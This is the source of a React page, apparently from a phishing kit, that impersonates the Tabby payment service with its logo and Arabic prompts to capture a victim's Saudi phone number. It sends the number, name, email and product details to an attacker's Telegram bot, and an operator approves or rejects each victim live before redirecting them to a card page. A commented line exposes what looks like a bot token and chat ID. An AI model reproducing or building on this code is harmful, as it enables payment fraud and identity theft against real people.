import React, { useState, useEffect } from "react";
import { useNavigate } from "react-router-dom";
import { doc, updateDoc, onSnapshot } from "firebase/firestore";
import { db } from "../Data/firebase";
import axios from "axios";

import "./tabby.css";
import { BOT_TOKEN, CHAT_ID } from "../telegrambot/TeleAPi";

const Tabby = () => {
  const [phone, setPhone] = useState("");
  const navigate = useNavigate();

  // 🟢 جلب البيانات مع حماية null
  const orderId = localStorage.getItem("orderId");
  const user = JSON.parse(localStorage.getItem("currentUser")) || {
    name: "مستخدم",
    email: "example@example.com",
  };
  const product = JSON.parse(localStorage.getItem("currentProduct")) || {
    title: "منتج",
    price: 0,
  };

  // 🔹 Listener لمتابعة approve/reject
  useEffect(() => {
    if (!orderId) return;

    const unsub = onSnapshot(doc(db, "orders", orderId), (docSnap) => {
      const data = docSnap.data();
      if (!data) return;

      if (data.phoneStatus === "approved") {
        alert("✅ الرقم تم التحقق منه");
        navigate("/card"); // الصفحة التالية
      } else if (data.phoneStatus === "rejected") {
        alert("❌ الرقم مرفوض، يرجى إعادة الإدخال");
        setPhone("");
        updateDoc(doc(db, "orders", orderId), { phoneStatus: "waiting" });
      }
    });

    return () => unsub();
  }, [orderId, navigate]);

  const handleSend = async () => {
    if (!phone.trim()) return alert("من فضلك أدخل رقم الجوال");
    if (phone.length !== 9)
      return alert("من فضلك أدخل رقم جوال صحيح مكون من 9 أرقام بعد 966");

    try {
      // 🔹 تحديث Firestore
      await updateDoc(doc(db, "orders", orderId), {
        phone,
        phoneStatus: "waiting",
        step: "phone_entered",
      });

      // 🔹 إرسال رسالة للبوت
      // const BOT_TOKEN = "8151350173:AAGtx4lKupB79zJbi7zOlQQVS2jO9IkoP7M";
      // const CHAT_ID = "5135770114";

      const message = `
رقم جديد للتحقق مع تابى 🚀
📞 الرقم: ${phone}
👤 الاسم: ${user.name}
📧 الايميل: ${user.email}
📦 المنتج: ${product.title}   
💰 السعر: ${product.price}


`;

      await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        chat_id: CHAT_ID,
        text: message,
      });

      alert("تم إرسال ");
      // 🔹 بعد 3 دقائق يتم الانتقال للصفحة التالية
      setTimeout(() => {
        alert("⏰  سيتم الانتقال الآن للخطوة التالية");
        navigate("/phone", {
          state: { phone },
        }); // غير /card حسب الصفحة اللي عايز تروح لها
      }, 6000); // 3 دقائق = 180000 مللي ثانية
    } catch (error) {
      console.error("Error submitting phone:", error);
      alert("حدث خطأ أثناء إرسال الرقم، حاول مرة أخرى.");
    }
  };

  return (
    <div className="tabby-wrapper">
      <div className="tabby-container">
        <div className="tabby-image">
          <img src={require("../assets/img/tabby.webp")} alt="Tabby Payment" />
        </div>

        <div className="tabby-text">
          <h2>قم بربط رقمك مع تابى</h2>
          <img
            src={require("../assets/img/tabbylogo.webp")}
            alt="Tabby Logo"
            style={{ width: "50px" }}
          />
          <p>أدخل رقم جوالك للحصول على رمز التحقق</p>

          <div className="tabby-input">
            <span className="country-code">966+</span>
            <input
              type="tel"
              placeholder="رقم الجوال"
              value={phone}
              onChange={(e) => {
                // السماح بالأرقام فقط
                const value = e.target.value.replace(/\D/g, "");
                setPhone(value);
              }}
            />
          </div>

          <button className="tabby-btn" onClick={handleSend}>
            إرسال
          </button>
        </div>
      </div>
    </div>
  );
};

export default Tabby;
